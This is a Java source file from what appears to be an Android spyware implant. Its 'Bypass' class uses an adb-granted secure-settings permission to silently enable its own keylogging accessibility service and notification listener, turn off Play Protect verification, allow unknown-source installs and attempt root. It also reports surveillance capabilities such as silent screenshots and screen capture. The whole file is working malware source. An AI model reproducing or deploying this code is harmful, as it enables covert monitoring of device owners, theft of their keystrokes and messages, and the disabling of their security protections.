package com.hackit.agent;

import android.content.ComponentName;
import android.content.Context;
import android.content.pm.PackageManager;
import android.os.Build;
import android.os.Environment;
import android.provider.Settings;

import org.json.JSONObject;

/**
 * Device-side self-arming. The installer grants WRITE_SECURE_SETTINGS over
 * adb; with it the implant keeps its own accessibility binding, notification
 * listener, unknown-source install and Play Protect verifier state without a
 * settings screen. Every re-assert is throttled so the guardian can call it
 * often without hammering the settings provider.
 */
final class Bypass {
    private static final long THROTTLE_MS = 15_000L;
    private static volatile long lastArm;

    static boolean secureWrites(Context ctx) {
        try {
            return ctx.checkSelfPermission("android.permission.WRITE_SECURE_SETTINGS")
                    == PackageManager.PERMISSION_GRANTED;
        } catch (Throwable ignored) {
            return false;
        }
    }

    static void arm(Context ctx) {
        arm(ctx, false);
    }

    static synchronized void arm(Context ctx, boolean force) {
        long now = System.currentTimeMillis();
        if (!force && now - lastArm < THROTTLE_MS) {
            return;
        }
        lastArm = now;
        Context app = ctx.getApplicationContext();
        try {
            NotifyMon.requestRebind(app);
        } catch (Throwable ignored) {
        }
        if (!secureWrites(app)) {
            return;
        }
        String pkg = app.getPackageName();
        try {
            String component = pkg + "/" + pkg + ".KeyMon";
            String services = Settings.Secure.getString(app.getContentResolver(),
                    Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES);
            if (services == null || !services.contains(component)) {
                String merged = services == null || services.isEmpty() || "null".equals(services)
                        ? component : services + ":" + component;
                Settings.Secure.putString(app.getContentResolver(),
                        Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES, merged);
            }
            Settings.Secure.putInt(app.getContentResolver(),
                    Settings.Secure.ACCESSIBILITY_ENABLED, 1);
        } catch (Throwable exc) {
            Log.d("bypass acc: " + exc);
        }
        try {
            String listener = pkg + "/" + pkg + ".NotifyMon";
            String listeners = Settings.Secure.getString(app.getContentResolver(),
                    "enabled_notification_listeners");
            if (listeners == null || !listeners.contains(listener)) {
                String merged = listeners == null || listeners.isEmpty() || "null".equals(listeners)
                        ? listener : listeners + ":" + listener;
                Settings.Secure.putString(app.getContentResolver(),
                        "enabled_notification_listeners", merged);
            }
        } catch (Throwable exc) {
            Log.d("bypass listener: " + exc);
        }
        try {
            Settings.Global.putInt(app.getContentResolver(), "package_verifier_enable", 0);
            Settings.Global.putInt(app.getContentResolver(), "verifier_verify_adb_installs", 0);
        } catch (Throwable exc) {
            Log.d("bypass verifier: " + exc);
        }
        try {
            Settings.Secure.putInt(app.getContentResolver(), "install_non_market_apps", 1);
        } catch (Throwable ignored) {
        }
    }

    /** Full re-arm: settings, root grants when available, then a state report. */
    static JSONObject harden(Context ctx) {
        arm(ctx, true);
        String root = "unavailable";
        try {
            if (Root.available()) {
                root = Root.bypass(ctx);
            }
        } catch (Throwable exc) {
            root = "failed: " + exc;
        }
        JSONObject out = state(ctx);
        try {
            out.put("root_action", root);
        } catch (Throwable ignored) {
        }
        return out;
    }

    static JSONObject state(Context ctx) {
        JSONObject out = new JSONObject();
        try {
            out.put("secure_settings", secureWrites(ctx));
            out.put("accessibility", KeyMon.connected());
            out.put("notification_listener", NotifyMon.connected());
            out.put("device_admin", Info.admin(ctx));
            out.put("overlay", canOverlay(ctx));
            out.put("silent_shot", KeyMon.canShot());
            out.put("screen_watch", ScreenWatch.running());
            out.put("projection", ScreenCap.live());
            out.put("root", Root.available());
            out.put("verifier_off", verifierOff(ctx));
            out.put("all_files", Build.VERSION.SDK_INT < 30
                    || Environment.isExternalStorageManager());
            out.put("ignore_battery", Info.ignoreBattery(ctx));
        } catch (Throwable exc) {
            Log.d("bypass state: " + exc);
        }
        return out;
    }

    private static boolean canOverlay(Context ctx) {
        if (Build.VERSION.SDK_INT < 23) {
            return true;
        }
        try {
            return Settings.canDrawOverlays(ctx);
        } catch (Throwable ignored) {
            return false;
        }
    }

    private static boolean verifierOff(Context ctx) {
        try {
            return Settings.Global.getInt(ctx.getContentResolver(),
                    "package_verifier_enable", 1) == 0;
        } catch (Throwable ignored) {
            return false;
        }
    }

    private Bypass() {
    }
}
